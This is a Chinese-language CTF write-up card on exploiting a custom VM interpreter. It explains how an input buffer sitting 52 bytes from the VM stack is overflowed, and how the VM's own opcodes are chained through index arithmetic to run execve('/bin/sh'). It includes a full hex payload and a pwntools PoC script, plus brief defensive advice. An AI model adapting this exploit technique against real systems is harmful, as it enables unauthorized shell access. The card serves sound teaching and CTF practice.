---
id: ctf-pwn-custom-vm-stack-overlap-syscall-eip-index-execve
title: 自定义栈式 VM 解释器 Pwn：输入缓冲与 VM 栈在 mmap 区相邻（相差 0x34=52 字节），超长输入覆盖 VM 栈；用 VM 自带 opcode（base_stack/stack/push/syscall_eip 及 rdi/rsi/rax/rdx/syscall）按 syscall_eip = syscall_eip_start + 4*(imm+3) 的索引算术两段跳转，构造 push /sh、push /bin + rax=0x3b 的 execve
type: scenario
domain: ctf
path: ctf/pwn
technique: custom-vm-stack-overlap-syscall-eip-index-execve
tags:
- ctf
- pwn
- vm
- custom-vm
- syscall
- execve
- stack-overflow
- x86-64
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1440
  verified_at: '2026-12-20T21:21:59+08:00'
  notes: 已对照原文与图 12-14 核对：>52 字节 crash、0x7ffff7ff3fc0 与 0x7ffff7ff3ff4 差 0x34、syscall_eip=syscall_eip_start+4*(imm+3)、0xFFFFFBFD/0xFFFFFBED 两段跳转、stack_offset 0x140、payload 十六进制与原文逐字节一致；卡片无赛事名/题名/flag 值。
url: /docs/ctf/pwn/ctf-pwn-custom-vm-stack-overlap-syscall-eip-index-execve/
draft: false
kb_aliases:
- 自定义虚拟机 pwn
- VM 解释器栈溢出
- syscall_eip 索引计算
- VM opcode execve
- push /sh push /bin syscall
- mmap 输入缓冲与 VM 栈相邻
---

## 一句话结论

一个自定义栈式 VM 解释器：用户输入被写进 mmap 区的 payload 地址（0x7ffff7ff3fc0），与 VM 自己的栈（0x7ffff7ff3ff4 起）只差 0x34=52 字节，输入超过 52 字节（含回车）就会覆盖 VM 栈并 crash——这正是「切换虚拟机 eip」的点。利用 VM 自带的 opcode（4 字节指令号 + 操作数）完成两段 `syscall_eip = syscall_eip_start + 4*((signed int)pop_stack + 3)` 索引跳转回到 payload 内，再 push `/sh`、push `/bin` 并在栈上拼出 `/bin/sh`，设置 rdi=stack、rax=0x3b、rsi/rdx=0 后 `syscall` 执行 execve 拿 shell。

## 原理

- **VM 结构**：VM 由指令号(4 字节小端) + 操作数组成，指令号映射到一张处理函数表；特殊指令 `syscall_eip` 会按 `syscall_eip = (__int64)syscall_eip_start + 4 * ((signed int)re(pop stack) + 3)` 从栈顶取一个有符号数当索引，算出下一条要执行的「伪指令地址」，等于是可被数据驱动的变相跳转。
- **溢出点**：输入缓冲在 mmap 区（payload 地址 0x7ffff7ff3fc0），VM 栈指针 0x7ffff7ff3ff4 与之相距 0x34=52 字节；输入长度 > 52 即覆盖 VM 栈（原文：大于 52 时 crash，gdb 可定位到切换虚拟机 eip 的位置）。
- **两段跳转**：第一段把栈顶设为 0xFFFFFBFD 使 `syscall_eip` 指向 0x7ffff7ff4000 附近（`(((0x7ffff7ff4000 - 0x7ffff7ff5000) >> 2) - 3) = 0xFFFFFBFD`）；第二段在 0xFFFFFBED 的位置用 `(((0x7ffff7ff3fc0 - 0x7ffff7ff5000) >> 2) - 3) = 0xFFFFFBED` 把 eip 拉回 payload 起点（前 52 字节还要用来填充溢出段，所以必须二次跳转）。
- **栈偏移**：`stack_offset = (target_base_stack - mmap_0x2000)/4 = (0x7ffff7ff3500 - 0x7ffff7ff3000)/4 = 0x140`。
- **用 VM 指令拼 execve**：`07` = push 立即数（先 push `"/sh\0"` 再 push `"/bin"`，栈上自然连成 `/bin/sh\0`）；`0d/1a/01/04` 设置 syscall_rdi/rsi/rax/rdx（rdi=stack 指向 `/bin/sh`，rsi/rdx 读取 `*(_DWORD *)curren_buf` 处值 0，rax=0x3b）；`0e` = syscall。

## 触发条件

- 自定义 VM 解释器，指令流来自用户输入；
- 输入缓冲与 VM 栈/状态变量在同一 mmap 区且距离近，超长输入能覆盖 VM 栈；
- VM 存在可用索引算术控制下一条指令地址的 opcode（如 `syscall_eip`）；
- VM 支持 push/通用寄存器设置/syscall 类 opcode（或可泄漏）。

## 利用步骤

1. 先试长度：输入 52 字节以内正常，超过即 Segmentation fault → 说明输入缓冲紧贴 VM 栈（0x7ffff7ff3fc0 与 0x7ffff7ff3ff4 差 0x34）。
2. gdb 定位崩溃点与全局变量（current_buf / curren_buf_start / stack_base / stack / mmap_0x2000 的地址），确认 `syscall_eip = syscall_eip_start + 4*(imm+3)` 公式。
3. 算两段跳转索引：第一段 0xFFFFFBFD（指向 0x7ffff7ff4000），第二段 0xFFFFFBED（回到 payload 0x7ffff7ff3fc0）。
4. 按 VM 编码写 payload：`13`（base_stack）/`12`（stack）/`07+0xFFFFFBFD`/`06`（syscall_eip 触发第一跳），补满 52 字节，再放 `0xFFFFFBED`、`0x400/0x140` 偏移、push /sh、push /bin、rdi/rsi/rax(0x3b)/rdx、`0e` syscall。
5. 发送 payload 后进入 interactive 拿 shell，再读取平台 token→flag。

## PoC

payload 结构（原文）：

```text
13 00 00 00                 base_stack = (re(pop stack) * 4) + mmap_0x2000 = mmap_0x2000+0x500
12 00 00 00                 stack = base_stack
07 00 00 00 ff ff fb fd     push FFFFFBFD
06 00 00 00                 syscall_eip = syscall_eip_start + 4 * ((signed int)re(pop stack) + 3)
<...补充满 52 个字节...>
ff ff fb ed                 stack 指向这边，用来计算 syscall_eip 偏移
00 00 01 40 00 00 01 40     用来计算栈偏移
07 00 00 00 2f 73 68 00     push /sh\0
07 00 00 00 2f 62 69 6e     push /bin
0d 00 00 00                 syscall_rdi = stack
1a 00 00 00 00 00 00 00     syscall_rsi = (signed int)re(*(_DWORD *)curren_buf)   # 0
01 00 00 00 00 00 00 3b     syscall_rax = 0x3b (execve)
04 00 00 00 00 00 00 00     syscall_rdx = 0
0e 00 00 00                 syscall
```

```python
from pwn import *
payload = "\x13\x00\x00\x00\x12\x00\x00\x00\x07\x00\x00\x00\xff\xff\xfb\xfd\x06\x00\x00\x00"
payload += 'A' * (52 - len(payload))
payload += "\xff\xff\xfb\xed\x00\x00\x01\x40\x00\x00\x01\x40\x07\x00\x00\x00\x2f\x73\x68\x00\x07\x00\x00\x00\x2f\x62\x69\x6e\x0d\x00\x00\x00\x1a\x00\x00\x00\x00\x00\x00\x00\x01\x00\x00\x00\x00\x00\x00\x3b\x04\x00\x00\x00\x00\x00\x00\x00\x0e\x00\x00\x00"
p.sendafter("hello\n", payload)
p.interactive()
```

## 变体与关联

- 关联：[[ctf-pwn-printf-handler-vm-negative-eip-data-oob-escape-rop]]（printf handler 当 VM 用、负 eip 执行 vm_data 字节码的另一种 VM 逃逸）。
- 关联：[[ctf-pwn-vm-32bit-oob-rw-code-end-push-freehook]]、[[ctf-pwn-lc3-vm-escape-register-pair-oob-mmap-libc-adjacent]]（其它 VM 类 pwn）。
- 变体：也可以不用 execve，改为 ORW 的 syscall 序列；若 VM 指令只能索引到处理函数表内，则可借索引但需找表内可用 gadget。

## 检测与防御

- 本卡为 CTF VM pwn 题解题手法。
- 程序侧：输入缓冲与 VM 内部分配隔离；长度严检；所有索引（尤其以栈数据计算函数指针/指令地址）做边界校验，禁止负索引。
- 做题侧要点：先量输入长度上限与崩溃点，读 gdb 里的全局变量与跳转公式，寻找可用的 push/寄存器/syscall 类 opcode 直接拼 execve。
